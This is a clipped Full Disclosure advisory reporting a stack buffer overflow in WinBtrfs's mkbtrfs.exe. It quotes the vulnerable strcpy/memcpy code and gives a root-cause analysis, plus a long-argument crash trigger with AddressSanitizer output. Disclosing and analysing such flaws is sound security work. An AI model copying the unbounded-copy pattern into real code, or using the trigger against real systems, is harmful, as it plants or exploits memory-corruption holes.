---
title: WinBtrfs — Stack-Based Buffer Overflow in mkbtrfs.exe
source: https://seclists.org/fulldisclosure/2026/Dec/91
source_host: seclists.org
clip_date: 2026-12-30T05:10:05+08:00
trace_id: c86ff2a8-698d-4434-8202-3eefecd9033b
content_hash: 103cbf639c0fcc4970adc61718597f456824aa919f27d5d395b2d6e2f6dbc502
status: synced
tags: []
series: null
feed_source: Full Disclosure·漏洞披露
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 44575244-d011-819e-9fee-c190fd244e2c
ioc: null
---

## Full Disclosure mailing list archives

## WinBtrfs — Stack-Based Buffer Overflow in mkbtrfs.exe

* * *

*From*: Ron E <ronaldjedgerson () gmail com>  
*Date*: Mon, 28 Dec 2026 23:16:25 -0500  

* * *

```python
*Description*

A stack-based buffer overflow vulnerability was discovered in the WinBtrfs
filesystem formatting utility, mkbtrfs.exe, due to insufficient bounds
checking during command-line argument processing.

The application copies user-controlled input into a fixed-size
stack-allocated buffer without validating the length of the supplied input
against the destination buffer's capacity. This results in an out-of-bounds
memory write and abnormal termination of the instrumented application.

*Vulnerable Source Code*
Source file: src/mkbtrfs/mkbtrfs.c
Function: main()
Affected lines: 103–111
char cmd[255], *colon;

colon = strstr(argv[i], ":");

if (colon) {
    memcpy(cmd, argv[i] + 1, colon - argv[i] - 1);
    cmd[colon - argv[i] - 1] = 0;
} else
    strcpy(cmd, argv[i] + 1);

The application fails to enforce the destination buffer's capacity before
performing memory-copy operations.

*Root Cause Analysis*
The root cause is improper bounds checking during command-line argument
processing.

The affected implementation contains three unsafe operations:
* Line 108: Memory copying using memcpy() without destination capacity
validation.
* Line 109: Null-terminator assignment without destination index validation.
* Line 111: Unbounded string copying using strcpy().
These operations occur before the application determines whether the
supplied command-line option is valid.

The strcpy() operation was dynamically confirmed to cause a stack-based
buffer overflow. The remaining bounds-checking deficiencies were identified
through manual source code analysis.

*Proof-of-Concept Validation*
ARG="/$(printf 'A%.0s' {1..260})"
prlctl exec "Windows 11" cmd /c 'C:\btrfs\build-win\mkbtrfs-asan-x86.exe'
"$ARG" 2>&1

=================================================================
==4328==ERROR: AddressSanitizer: stack-buffer-overflow
WRITE of size 261

#1 in main C:\btrfs\src\mkbtrfs\mkbtrfs.c:111

Address 0x004ff31f is located in stack of thread T0
at offset 271 in frame

#0 in main C:\btrfs\src\mkbtrfs\mkbtrfs.c:81

This frame has 9 object(s):
    [16, 271) 'cmd'

SUMMARY: AddressSanitizer: stack-buffer-overflow
C:\btrfs\src\mkbtrfs\mkbtrfs.c:111 in main


Ron Edgerson
Vulnerability Researcher & Exploit Developer

CVE Research | Binary Exploitation | Application & Systems Security
Responsible Disclosure • Proof-of-Concept Development

🌐 https://github.com/ob1sec
🔗 https://www.linkedin.com/in/ronedgerson1
<https://linkedin.com/in/yourhandle>
_______________________________________________
Sent through the Full Disclosure mailing list
https://nmap.org/mailman/listinfo/fulldisclosure
Web Archives & RSS: https://seclists.org/fulldisclosure/
```
